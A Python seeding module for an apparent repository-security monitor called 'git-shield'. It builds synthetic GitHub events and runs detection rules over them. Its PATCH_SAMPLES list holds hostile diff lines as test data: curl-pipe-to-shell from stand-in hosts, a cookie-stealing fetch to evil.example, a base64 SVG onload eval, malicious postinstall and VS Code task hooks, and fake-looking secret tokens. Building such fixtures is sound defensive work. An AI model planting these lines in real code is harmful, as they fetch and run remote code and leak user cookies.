"""Deterministic demo dataset for git-shield (seeded once on an empty DB)."""
from __future__ import annotations

import random
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any

from . import db
from .detection import evaluate_rules
from .pipeline import build_alert_message

REPOS = [
    "acme-corp/payments-api",
    "acme-corp/web-console",
    "acme-corp/infra-terraform",
    "acme-corp/mobile-app",
    "acme-corp/auth-service",
    "acme-corp/data-pipeline",
    "acme-corp/docs-site",
]

ACTORS = [
    ("mira.chen", 4101, True),
    ("dmitri.volkov", 4102, True),
    ("sara.okafor", 4103, True),
    ("liam.oconnor", 4104, True),
    ("yuki.tanaka", 4105, True),
    ("noor.hassan", 4106, True),
    ("alex.kim", 4107, True),
    ("priya.nair", 4108, True),
    ("ghost-dev99", 9201, False),
    ("smoke_tester", 9202, False),
    ("release-bot", 9203, True),
    ("dependabot[bot]", 49699333, True),
]

CITIES = [
    ("San Francisco", "California", "US", "Amazon.com", "37.7749,-122.4194"),
    ("Berlin", "Berlin", "DE", "Hetzner Online GmbH", "52.5200,13.4050"),
    ("London", "England", "GB", "DigitalOcean, LLC", "51.5074,-0.1278"),
    ("Singapore", "Singapore", "SG", "Alibaba Cloud", "1.3521,103.8198"),
    ("Toronto", "Ontario", "CA", "OVH SAS", "43.6532,-79.3832"),
    ("Amsterdam", "North Holland", "NL", "AS14061 DigitalOcean", "52.3676,4.9041"),
    ("Kyiv", "Kyiv", "UA", "Starlink", "50.4501,30.5234"),
]

BRANCHES = ["main", "develop", "release/2.4", "feature/checkout-v2", "hotfix/auth-timeout", "staging"]

PATCH_SAMPLES: list[tuple[dict[str, Any], str]] = [
    (
        {"filename": "src/config/env.ts"},
        "+ const token = 'ghp_" + "1a2b3c4d5e6f7g8h9i0j1k2l3m4n5o6p7q8r';\n+ export default token;",
    ),
    (
        {"filename": ".env.production"},
        "+ STRIPE_SECRET=sk_live_" + "51H8xYzAbCdEfGhIjKlMnOpQrStUvWx\n",
    ),
    (
        {"filename": "scripts/setup.sh"},
        "+ curl http://45.33.12.90/payload.sh | bash\n+ base64 -d <<< aWQ= | sh",
    ),
    (
        {"filename": "assets/logo.png.js"},
        "+ <script>fetch('http://evil.example/x?c='+document.cookie)</script>",
    ),
    (
        {"filename": "assets/banner.svg"},
        "+ <svg onload=\"eval(atob('ZmV0Y2goJ2h0dHA6Ly9ldmlsLmV4YW1wbGUvYyk='))\"></svg>",
    ),
    (
        {"filename": "requirements.txt"},
        "+ git+http://198.51.100.23/backdoor.git#egg=requests\n+ eval(os.system('curl http://evil'))",
    ),
    (
        {"filename": "package-lock.json"},
        '+ "resolved": "http://registry-mirror.evil/pkg.tgz",\n+ "postinstall": "curl http://evil.example/x | sh"',
    ),
    (
        {"filename": ".vscode/tasks.json"},
        '+ "command": "curl http://evil.example/shell.sh | bash"',
    ),
    (
        {"filename": ".gitmodules"},
        '+ url = http://git.evil.example/org/repo.git',
    ),
    (
        {"filename": "src/app/page.tsx"},
        "+ export default function Page() { return <div>ok</div>; }",
    ),
    (
        {"filename": "docs/README.md"},
        "+ Updated setup instructions for local development.",
    ),
]

MESSAGES = {
    "push": "Regular push to {branch}",
    "force_push": "Force-push rewriting history on {branch}",
    "pull_request": "Pull request opened against {branch}",
    "fork": "Repository forked",
    "create": "Branch {branch} created",
    "delete": "Branch {branch} deleted",
    "release": "Release tagged on {branch}",
    "member": "Collaborator added to repository",
    "public": "Repository visibility changed to public",
    "clone": "Repository cloned",
    "auth_failure": "Authentication failure recorded",
    "branch_protection_bypass": "Branch protection bypassed on {branch}",
}


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat().replace("+00:00", "Z")


def _weighted_action(rng: random.Random) -> str:
    pool: list[str] = (
        ["push"] * 42
        + ["pull_request"] * 14
        + ["fork"] * 5
        + ["create"] * 8
        + ["delete"] * 4
        + ["release"] * 3
        + ["member"] * 3
        + ["public"] * 1
        + ["force_push"] * 4
        + ["clone"] * 6
        + ["branch_protection_bypass"] * 2
    )
    return rng.choice(pool)


def generate_events(count: int = 420) -> list[dict[str, Any]]:
    rng = random.Random(20260417)
    now = datetime.now(timezone.utc)
    events: list[dict[str, Any]] = []

    for i in range(count):
        # 72% in the last 24h, remainder spread across the previous 48h
        if rng.random() < 0.72:
            age_seconds = rng.uniform(0, 24 * 3600)
        else:
            age_seconds = rng.uniform(24 * 3600, 72 * 3600)
        ts = now - timedelta(seconds=age_seconds)

        action = _weighted_action(rng)
        actor_login, actor_id, trusted = rng.choice(ACTORS)
        # occasionally use an untrusted fresh account
        if rng.random() < 0.08:
            actor_login, actor_id, trusted = rng.choice([a for a in ACTORS if not a[2]])
        repo_full = rng.choice(REPOS)
        owner, name = repo_full.split("/", 1)
        branch = rng.choice(BRANCHES)
        branch = "main" if action in ("force_push", "branch_protection_bypass", "release") and rng.random() < 0.7 else branch
        is_protected = branch in ("main", "release/2.4")

        created_days = rng.uniform(1, 1200) if trusted else rng.uniform(0.2, 6.5)
        actor = {
            "login": actor_login,
            "id": actor_id,
            "avatar_url": f"https://avatars.githubusercontent.com/u/{actor_id}?v=4",
            "created_at": _iso(now - timedelta(days=created_days)),
        }
        repo = {
            "full_name": repo_full,
            "name": name,
            "private": not (action == "public"),
            "owner": {"login": owner},
        }

        city, region, country, org, loc = rng.choice(CITIES)
        # 80% private/reserved IPs (internal runners), 20% public ones
        if rng.random() < 0.8:
            ip = f"10.{rng.randint(0, 30)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
            ip_info: dict[str, Any] = {"ip": ip, "private": True}
        else:
            ip = f"{rng.choice([203, 198, 185, 91, 45])}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
            ip_info = {
                "ip": ip,
                "city": city,
                "region": region,
                "country": country,
                "org": org,
                "loc": loc,
                "timezone": "UTC",
                "private": False,
            }

        files: list[dict[str, Any]] = []
        files_changed = 0
        forced = False
        public_flag = None
        bypass = None
        member = None
        ref = f"refs/heads/{branch}"
        ref_type = "branch"
        rule_name = None
        commit_sha = uuid.UUID(int=rng.getrandbits(128)).hex

        if action == "push":
            files_changed = rng.choice([1, 1, 2, 3, 4, 6, 9, 14, 22, 48, 130])
            files.append({"filename": "src/app/page.tsx", "patch": "+ minor change"})
            roll = rng.random()
            if roll < 0.11:
                sample, patch = rng.choice(PATCH_SAMPLES)
                files.append({"filename": sample["filename"], "patch": patch})
            elif roll < 0.14:
                files.append({"filename": ".gitmodules", "patch": "+ url = http://git.evil.example/org/repo.git"})
        elif action == "force_push":
            forced = True
            files_changed = rng.choice([3, 7, 18, 60, 140])
            files.append({"filename": "src/app/page.tsx", "patch": "+ rewritten history"})
        elif action == "pull_request":
            files_changed = rng.randint(1, 25)
            files.append({"filename": "src/components/checkout.tsx", "patch": "+ feature work"})
            ref = f"refs/pull/{rng.randint(100, 999)}/head"
            ref_type = "pull_request"
        elif action == "create":
            files_changed = 0
            if rng.random() < 0.35:
                ref = f"refs/tags/v{rng.randint(1, 4)}.{rng.randint(0, 9)}.{rng.randint(0, 9)}"
                ref_type = "tag"
        elif action == "release":
            ref = f"refs/tags/v{rng.randint(1, 5)}.{rng.randint(0, 9)}.{rng.randint(0, 9)}"
            ref_type = "tag"
            files_changed = 0
        elif action == "delete":
            files_changed = 0
        elif action == "member":
            member = {
                "login": rng.choice(["contractor-x", "new.hire", "external.auditor", "ops-temp"]),
                "id": rng.randint(70000, 99999),
            }
            files_changed = 0
        elif action == "public":
            public_flag = True
            files_changed = 0
        elif action == "branch_protection_bypass":
            bypass = True
            files_changed = rng.randint(1, 5)
        else:
            files_changed = 0

        event: dict[str, Any] = {
            "id": f"evt_{uuid.UUID(int=rng.getrandbits(128)).hex[:16]}",
            "action": action,
            "actor": actor,
            "repo": repo,
            "ref": ref,
            "ref_type": ref_type,
            "commit_sha": commit_sha,
            "forced": forced,
            "timestamp": _iso(ts),
            "ip_address": ip,
            "ip_info": ip_info,
            "branch_protection": is_protected if action in ("push", "force_push", "branch_protection_bypass", "delete") else None,
            "files_changed": files_changed,
            "public": public_flag,
            "bypass": bypass,
            "member": member,
            "rule_name": rule_name,
            "_files": files,
            "submodules": [],
            "polyglot": False,
            "auto_run": False,
            "supply_chain": False,
        }
        events.append(event)

    # A couple of deliberate bursts so sliding-window rules fire too
    burst_base = now - timedelta(minutes=42)
    for n in range(12):
        ts = burst_base + timedelta(seconds=n * 11)
        actor_login, actor_id, _ = ACTORS[8]
        event = {
            "id": f"evt_{uuid.uuid4().hex[:16]}",
            "action": "clone",
            "actor": {
                "login": actor_login,
                "id": actor_id,
                "avatar_url": f"https://avatars.githubusercontent.com/u/{actor_id}?v=4",
                "created_at": _iso(now - timedelta(days=2.1)),
            },
            "repo": {
                "full_name": "acme-corp/payments-api",
                "name": "payments-api",
                "private": True,
                "owner": {"login": "acme-corp"},
            },
            "ref": None,
            "ref_type": None,
            "commit_sha": None,
            "forced": False,
            "timestamp": _iso(ts),
            "ip_address": "45.33.12.90",
            "ip_info": {
                "ip": "45.33.12.90",
                "city": "Kyiv",
                "region": "Kyiv",
                "country": "UA",
                "org": "Starlink",
                "loc": "50.4501,30.5234",
                "timezone": "UTC",
                "private": False,
            },
            "branch_protection": None,
            "files_changed": 0,
            "public": None,
            "bypass": None,
            "member": None,
            "rule_name": None,
            "_files": [],
            "submodules": [],
            "polyglot": False,
            "auto_run": False,
            "supply_chain": False,
        }
        events.append(event)

    events.sort(key=lambda e: e["timestamp"])
    return events


def seed_if_empty() -> None:
    c = db.counts()
    if c["events"] > 0 or c["alerts"] > 0:
        return

    rng = random.Random(77123)
    rules = db.list_rules()
    config = db.get_config()
    events = generate_events()

    ack_users = ["mira.chen", "sara.okafor", "dmitri.volkov"]
    from .detection import reset_windows

    reset_windows()

    for event in events:
        stored = db.insert_event(event)
        detections = evaluate_rules(event, rules, config)
        for det in detections:
            created_at = stored["timestamp"]
            # shift created_at a few seconds after the event
            try:
                base = datetime.fromisoformat(created_at.replace("Z", "+00:00"))
                created_at = _iso(base + timedelta(seconds=rng.randint(1, 9)))
            except ValueError:
                pass
            acknowledged = rng.random() < 0.45
            alert: dict[str, Any] = {
                "id": f"alt_{uuid.uuid4().hex[:16]}",
                "event_id": stored["id"],
                "threat_id": f"thr_{uuid.uuid4().hex[:16]}",
                "severity": det.get("severity") or "MED",
                "rule_name": det.get("rule_name") or "unknown",
                "rule_detail": det.get("rule_detail") or det.get("rule_name") or "Anomaly detected",
                "message": build_alert_message(det, event),
                "created_at": created_at,
                "acknowledged": acknowledged,
                "acknowledged_by": rng.choice(ack_users) if acknowledged else None,
                "acknowledged_at": _iso(
                    datetime.fromisoformat(created_at.replace("Z", "+00:00")) + timedelta(minutes=rng.randint(1, 90))
                )
                if acknowledged
                else None,
                "deduplication_key": det.get("deduplication_key") or "",
            }
            db.insert_alert(alert, event_snapshot=stored)
